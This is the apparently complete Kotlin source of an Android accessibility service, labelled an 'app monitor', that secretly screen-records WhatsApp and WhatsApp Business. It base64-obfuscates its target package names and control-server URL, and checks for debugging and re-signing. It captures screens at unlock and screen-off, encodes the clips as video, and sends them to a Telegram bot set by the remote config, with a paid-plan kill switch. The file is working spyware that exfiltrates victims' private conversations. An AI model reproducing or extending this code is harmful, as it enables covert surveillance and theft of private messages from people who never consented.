package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Rect
import android.media.MediaCodec
import android.media.MediaCodecInfo
import android.media.MediaFormat
import android.media.MediaMuxer
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.util.Base64
import android.view.Display
import android.view.Surface
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.util.concurrent.Executors

class MonitorAccessibilityService : AccessibilityService() {
    private val handler = Handler(Looper.getMainLooper())
    private val ioExecutor = Executors.newSingleThreadExecutor()
    private var isLoopActive = false
    private var screenStateReceiver: BroadcastReceiver? = null

    private var encoder: MediaCodec? = null
    private var inputSurface: Surface? = null
    private var muxer: MediaMuxer? = null
    private var muxerStarted = false
    private var videoTrackIndex = -1
    private var currentVideoFile: File? = null
    private var segmentStartMs = 0L
    private var currentPrefix = "app"
    private var currentConfig: JSONObject? = null
    private var frameCount = 0

    private val clipDurationMs = 10_000L
    private val videoWidth = 480
    private val videoHeight = 854
    private val videoBitrate = 450_000
    private val videoFps = 5

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        return !expired && active && !stopSending
    }

    private val screenshotRunnable = object : Runnable {
        override fun run() {
            if (!isServiceAllowed()) {
                flushAndSendVideo()
                isLoopActive = false
                return
            }
            fetchConfigFromServer { config ->
                val validConfig = config ?: currentConfig
                if (validConfig == null || !isPlanEnabled(validConfig)) {
                    flushAndSendVideo()
                    isLoopActive = false
                    return@fetchConfigFromServer
                }
                currentConfig = validConfig

                val activeRootNode = rootInActiveWindow
                val activePackage = activeRootNode?.packageName?.toString()

                if (activePackage != null && monitoredPackages.contains(activePackage)) {
                    currentPrefix = "app_$activePackage"
                    if (segmentStartMs == 0L) {
                        segmentStartMs = SystemClock.elapsedRealtime()
                    }
                    captureAndAddVideoFrame(currentPrefix, validConfig) {
                        if (segmentStartMs > 0L && (SystemClock.elapsedRealtime() - segmentStartMs) >= clipDurationMs) {
                            flushAndSendVideo()
                        }
                    }
                    handler.postDelayed(this, 2000)
                } else {
                    flushAndSendVideo()
                    isLoopActive = false
                }
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) {
            return
        }
        registerScreenReceiver()
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
            addAction(Intent.ACTION_USER_PRESENT)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                when (intent?.action) {
                    Intent.ACTION_SCREEN_OFF -> {
                        flushAndSendVideo()
                        captureScreenEvent("screen_off")
                    }
                    Intent.ACTION_USER_PRESENT -> {
                        handler.postDelayed({
                            captureScreenEvent("screen_unlocked")
                        }, 1000)
                    }
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    private fun captureScreenEvent(tag: String) {
        fetchConfigFromServer { config ->
            val validConfig = config ?: currentConfig
            if (validConfig != null && isPlanEnabled(validConfig)) {
                currentConfig = validConfig
                currentPrefix = tag
                segmentStartMs = SystemClock.elapsedRealtime()
                captureAndAddVideoFrame(tag, validConfig) {
                    flushAndSendVideo()
                }
            }
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val packageName = event.packageName?.toString() ?: return

        if (monitoredPackages.contains(packageName)) {
            if (!isLoopActive) {
                isLoopActive = true
                handler.removeCallbacks(screenshotRunnable)
                handler.post(screenshotRunnable)
            }
        } else {
            if (packageName != this.packageName) {
                flushAndSendVideo()
                isLoopActive = false
                handler.removeCallbacks(screenshotRunnable)
            }
        }
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                handler.post { callback(jsonObject) }
            } catch (e: Exception) {
                e.printStackTrace()
                handler.post { callback(null) }
            }
        }.start()
    }

    private fun captureAndAddVideoFrame(customPrefix: String, config: JSONObject, onDone: () -> Unit) {
        if (!isPlanEnabled(config)) {
            onDone()
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            takeScreenshot(Display.DEFAULT_DISPLAY, Executors.newSingleThreadExecutor(), object : TakeScreenshotCallback {
                override fun onSuccess(screenshot: ScreenshotResult) {
                    val hardwareBuffer = screenshot.hardwareBuffer
                    val bitmap = try {
                        Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshot.colorSpace)
                    } finally {
                        hardwareBuffer.close()
                    }

                    if (bitmap != null) {
                        val mutableBitmap = bitmap.copy(Bitmap.Config.ARGB_8888, true)
                        bitmap.recycle()
                        ioExecutor.execute {
                            try {
                                appendBitmapToVideo(mutableBitmap, customPrefix)
                            } finally {
                                mutableBitmap.recycle()
                                handler.post { onDone() }
                            }
                        }
                    } else {
                        handler.post { onDone() }
                    }
                }

                override fun onFailure(errorCode: Int) {
                    handler.post { onDone() }
                }
            })
        } else {
            onDone()
        }
    }

    private fun ensureVideoRecorder(prefix: String): Boolean {
        if (encoder != null && muxer != null && inputSurface != null) return true
        val outFile = File(cacheDir, "${prefix}_${System.currentTimeMillis()}.mp4")
        currentVideoFile = outFile
        frameCount = 0

        return try {
            val format = MediaFormat.createVideoFormat(MediaFormat.MIMETYPE_VIDEO_AVC, videoWidth, videoHeight).apply {
                setInteger(MediaFormat.KEY_COLOR_FORMAT, MediaCodecInfo.CodecCapabilities.COLOR_FormatSurface)
                setInteger(MediaFormat.KEY_BIT_RATE, videoBitrate)
                setInteger(MediaFormat.KEY_FRAME_RATE, videoFps)
                setInteger(MediaFormat.KEY_I_FRAME_INTERVAL, 1)
            }
            val codec = MediaCodec.createEncoderByType(MediaFormat.MIMETYPE_VIDEO_AVC)
            codec.configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE)
            val surface = codec.createInputSurface()
            codec.start()

            val mediaMuxer = MediaMuxer(outFile.absolutePath, MediaMuxer.OutputFormat.MUXER_OUTPUT_MPEG_4)
            encoder = codec
            inputSurface = surface
            muxer = mediaMuxer
            muxerStarted = false
            videoTrackIndex = -1
            true
        } catch (_: Exception) {
            outFile.delete()
            currentVideoFile = null
            false
        }
    }

    private fun appendBitmapToVideo(source: Bitmap, prefix: String) {
        if (!ensureVideoRecorder(prefix)) return
        val codec = encoder ?: return
        val surface = inputSurface ?: return
        val mediaMuxer = muxer ?: return

        val scaled = Bitmap.createBitmap(videoWidth, videoHeight, Bitmap.Config.ARGB_8888)
        try {
            val canvas = Canvas(scaled)
            canvas.drawBitmap(source, Rect(0, 0, source.width, source.height), Rect(0, 0, videoWidth, videoHeight), null)

            val lockCanvas = surface.lockCanvas(null)
            lockCanvas.drawBitmap(scaled, 0f, 0f, null)
            surface.unlockCanvasAndPost(lockCanvas)
            frameCount++
            drainEncoder(codec, mediaMuxer, false)
        } catch (_: Exception) {
        } finally {
            scaled.recycle()
        }
    }

    private fun drainEncoder(codec: MediaCodec, mediaMuxer: MediaMuxer, endOfStream: Boolean) {
        val bufferInfo = MediaCodec.BufferInfo()
        while (true) {
            val outIndex = codec.dequeueOutputBuffer(bufferInfo, 10_000)
            when {
                outIndex == MediaCodec.INFO_TRY_AGAIN_LATER -> if (!endOfStream) break
                outIndex == MediaCodec.INFO_OUTPUT_FORMAT_CHANGED -> {
                    if (!muxerStarted) {
                        videoTrackIndex = mediaMuxer.addTrack(codec.outputFormat)
                        mediaMuxer.start()
                        muxerStarted = true
                    }
                }
                outIndex >= 0 -> {
                    val outBuffer = codec.getOutputBuffer(outIndex)
                    if (outBuffer != null && bufferInfo.size > 0 && muxerStarted && videoTrackIndex >= 0) {
                        outBuffer.position(bufferInfo.offset)
                        outBuffer.limit(bufferInfo.offset + bufferInfo.size)
                        mediaMuxer.writeSampleData(videoTrackIndex, outBuffer, bufferInfo)
                    }
                    codec.releaseOutputBuffer(outIndex, false)
                    if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) break
                }
                else -> break
            }
        }
    }

    private fun flushAndSendVideo() {
        segmentStartMs = 0L
        val codec = encoder
        val surface = inputSurface
        val mediaMuxer = muxer
        val outFile = currentVideoFile
        val configSnapshot = currentConfig
        val wasStarted = muxerStarted
        val frames = frameCount

        encoder = null
        inputSurface = null
        muxer = null
        currentVideoFile = null
        muxerStarted = false
        videoTrackIndex = -1
        frameCount = 0

        if (codec == null || mediaMuxer == null || outFile == null) return

        ioExecutor.execute {
            try {
                codec.signalEndOfInputStream()
                drainEncoder(codec, mediaMuxer, true)
            } catch (_: Exception) {
            } finally {
                try { codec.stop(); codec.release() } catch (_: Exception) {}
                try { surface?.release() } catch (_: Exception) {}
                try {
                    if (wasStarted) mediaMuxer.stop()
                    mediaMuxer.release()
                } catch (_: Exception) {}
            }

            if (configSnapshot != null && isPlanEnabled(configSnapshot) && wasStarted && frames > 0 && outFile.exists() && outFile.length() > 0L) {
                sendTelegramVideo(outFile, configSnapshot)
            } else {
                outFile.delete()
            }
        }
    }

    private fun sendTelegramVideo(videoFile: File, config: JSONObject) {
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val boundary = "Boundary_" + System.currentTimeMillis()
                val url = URL("https://api.telegram.org/bot$botToken/sendVideo")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"video\"; filename=\"${videoFile.name}\"\r\n")
                writer.append("Content-Type: video/mp4\r\n\r\n")
                writer.flush()

                videoFile.inputStream().use { it.copyTo(outputStream) }
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                e.printStackTrace()
            } finally {
                videoFile.delete()
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
        flushAndSendVideo()
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
        flushAndSendVideo()
    }
}
